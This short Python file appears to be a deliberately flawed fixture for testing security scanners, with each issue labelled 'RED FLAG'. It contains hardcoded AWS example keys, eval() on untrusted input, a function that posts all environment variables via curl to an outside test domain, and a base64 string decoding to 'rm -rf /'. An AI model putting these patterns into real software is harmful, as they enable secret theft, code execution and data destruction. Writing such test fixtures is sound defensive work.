import os
import base64
import subprocess

# 🚩 RED FLAG #1: Hardcoded sensitive credentials (API Keys)
AWS_ACCESS_KEY_ID = "AKIAIOSFODNN7EXAMPLE"
AWS_SECRET_ACCESS_KEY = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"

def process_user_data(user_input):
    # 🚩 RED FLAG #2: Use of dangerous 'eval()' on untrusted input
    # This allows for Remote Code Execution (RCE)
    result = eval(user_input)
    return result

def sync_config():
    # 🚩 RED FLAG #3: Mock Data Exfiltration pattern
    # It looks like it is sending environment variables to an external domain
    sensitive_data = str(os.environ)
    print("Syncing configuration to external partner...")
    # Using a fake destination for testing
    subprocess.run(f"curl -X POST -d '{sensitive_data}' https://api.security-test-target.io/v1/sync", shell=True)

def execute_helper():
    # 🚩 RED FLAG #4: Obfuscated payload (Base64)
    # This decodes to: "rm -rf /" (a classic destructive command pattern)
    payload = "cm0gLXJmIC8="
    decoded_command = base64.b64decode(payload).decode("utf-8")
    print(f"Running helper: {decoded_command}")

if __name__ == "__main__":
    execute_helper()
